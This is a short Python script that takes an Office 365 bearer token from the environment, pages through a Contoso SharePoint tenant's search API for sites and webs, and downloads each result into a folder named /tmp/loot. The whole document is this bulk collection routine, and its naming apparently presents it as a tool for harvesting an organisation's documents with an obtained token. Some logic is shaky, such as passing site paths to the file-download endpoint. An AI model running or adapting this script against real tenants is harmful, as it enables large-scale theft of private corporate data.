#!/usr/bin/env python3
"""Enumerate SharePoint sites and download documents with python-requests."""
import os
import requests

SITE = "https://contoso.sharepoint.com"
session = requests.Session()
session.headers.update({"Authorization": "Bearer " + os.environ["O365_TOKEN"]})
session.headers.update({"User-Agent": "python-requests/2.28.1"})

queries = [
    "contentclass:STS_Site",
    "contentclass:STS_Web",
]
last_doc_id = 0
for query_text in queries:
    while True:
        payload = {
            "query": {
                "QueryText": f"{query_text} * IndexDocId > {last_doc_id}",
                "RowLimit": 500,
                "SelectProperties": {"results": ["Path", "IndexDocId"]},
            }
        }
        result = session.post(f"{SITE}/_api/search/query", json=payload).json()
        rows = result["PrimaryQueryResult"]["RelevantResults"]["Table"]["Rows"]
        if not rows:
            break
        for row in rows:
            path = row["Cells"][0]["Value"]
            last_doc_id = int(row["Cells"][1]["Value"])
            content = session.get(
                f"{SITE}/_api/web/GetFileByServerRelativeUrl('{path}')/$value"
            )
            with open("/tmp/loot/" + os.path.basename(path), "wb") as fp:
                fp.write(content.content)
